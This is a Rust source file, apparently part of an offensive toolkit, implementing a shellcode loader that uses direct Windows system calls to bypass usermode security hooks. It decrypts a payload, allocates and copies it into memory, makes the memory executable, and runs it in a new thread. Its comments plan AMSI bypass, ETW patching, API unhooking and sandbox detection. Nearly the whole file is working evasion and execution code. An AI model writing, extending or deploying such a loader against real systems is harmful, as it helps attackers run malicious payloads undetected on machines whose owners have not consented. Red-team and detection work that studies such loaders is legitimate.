//! Direct system call loader implementation
//!
//! Uses direct syscalls to bypass usermode hooks.

use crate::config::LoaderConfig;
use crate::crypto;
use crate::loader::{LoaderHandle, LoaderType, ShellcodeLoader};
use crate::syscall::direct::DirectSyscall;
use crate::syscall::types::*;
use crate::syscall::{nt_success, NTSTATUS};
use crate::utils::error::{Error, Result};
use std::ptr;
use windows::Win32::Foundation::HANDLE;
use windows::Win32::System::Threading::GetCurrentProcess;

/// Loader using direct system calls
pub struct SyscallLoader {
    syscall: DirectSyscall,
}

impl SyscallLoader {
    /// Create a new syscall loader
    pub fn new() -> Result<Self> {
        Ok(Self {
            syscall: DirectSyscall::new()?,
        })
    }

    /// Decrypt shellcode if encryption is configured
    fn decrypt_if_needed(&self, shellcode: &[u8], config: &LoaderConfig) -> Result<Vec<u8>> {
        if let (Some(scheme), Some(key)) = (&config.crypto_scheme, &config.decryption_key) {
            crypto::decrypt_shellcode(shellcode, key, scheme)
        } else {
            Ok(shellcode.to_vec())
        }
    }

    /// Apply evasion techniques before loading
    fn apply_evasions(&self, config: &LoaderConfig) -> Result<()> {
        // TODO: Implement evasion techniques
        // - API unhooking
        // - AMSI bypass
        // - ETW patching
        // - Sandbox detection
        Ok(())
    }
}

impl ShellcodeLoader for SyscallLoader {
    fn load(&self, shellcode: &[u8], config: &LoaderConfig) -> Result<LoaderHandle> {
        unsafe {
            // Apply evasions first
            self.apply_evasions(config)?;

            // Decrypt shellcode if needed
            let decrypted = self.decrypt_if_needed(shellcode, config)?;

            // Get current process handle
            let process_handle = GetCurrentProcess();

            // Allocate memory with RW permissions
            let mut base_address: *mut std::ffi::c_void = ptr::null_mut();
            let mut region_size = decrypted.len();

            let status = self.syscall.nt_allocate_virtual_memory(
                process_handle,
                &mut base_address as *mut _,
                0,
                &mut region_size as *mut _,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE,
            )?;

            if !nt_success(status) {
                return Err(Error::from_ntstatus(status));
            }

            if base_address.is_null() {
                return Err(Error::Memory("Failed to allocate memory".to_string()));
            }

            // Copy shellcode to allocated memory
            ptr::copy_nonoverlapping(decrypted.as_ptr(), base_address as *mut u8, decrypted.len());

            // Change protection to RX (or RWX if needed)
            let new_protect = match config.evasion.memory_protection {
                crate::config::MemoryProtection::RxOnly => PAGE_EXECUTE_READ,
                crate::config::MemoryProtection::SleepEncryption => PAGE_EXECUTE_READ,
                crate::config::MemoryProtection::None => PAGE_EXECUTE_READWRITE,
            };

            let mut old_protect: u32 = 0;
            let status = self.syscall.nt_protect_virtual_memory(
                process_handle,
                &mut base_address as *mut _,
                &mut region_size as *mut _,
                new_protect,
                &mut old_protect as *mut _,
            )?;

            if !nt_success(status) {
                return Err(Error::from_ntstatus(status));
            }

            Ok(LoaderHandle {
                base_address,
                size: decrypted.len(),
                loader_type: LoaderType::DirectSyscall,
            })
        }
    }

    fn execute(&self, handle: &LoaderHandle) -> Result<()> {
        unsafe {
            // Get current process handle
            let process_handle = GetCurrentProcess();

            // Create thread to execute shellcode
            let mut thread_handle = HANDLE::default();
            let mut obj_attr = OBJECT_ATTRIBUTES::default();

            let status = self.syscall.nt_create_thread_ex(
                &mut thread_handle as *mut _,
                0x1FFFFF, // THREAD_ALL_ACCESS
                &mut obj_attr as *mut _,
                process_handle,
                handle.base_address,
                ptr::null_mut(),
                0, // No special flags
                0,
                0,
                0,
                ptr::null_mut(),
            )?;

            if !nt_success(status) {
                return Err(Error::from_ntstatus(status));
            }

            // Optionally wait for thread
            // For now, we'll just return immediately

            Ok(())
        }
    }

    fn cleanup(&self, handle: LoaderHandle) -> Result<()> {
        // TODO: Free memory using NtFreeVirtualMemory
        Ok(())
    }
}
